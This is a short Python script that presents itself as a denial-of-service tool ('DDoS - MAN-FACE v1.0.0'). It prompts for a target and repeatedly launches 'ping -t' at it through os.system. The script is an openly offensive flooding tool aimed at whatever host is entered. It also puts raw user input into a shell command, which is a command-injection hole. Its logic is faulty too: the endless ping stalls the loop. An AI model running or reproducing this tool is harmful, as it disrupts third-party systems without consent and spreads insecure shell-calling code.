import time
import os

def DDoS():
    print("\n    Run as admin for it to work. There's no botnets so for now it's a DoS")
    time.sleep(1)
    Target = input("\n    Enter target: ")
    time.sleep(0.5)

    for x in range(100):
        os.system(f"    ping -t {Target}")
    print(x)

def DDoSstart():
    os.system("cls && title DDoS - MAN-FACE v1.0.0")
    DDoS()
DDoSstart()

time.sleep(999)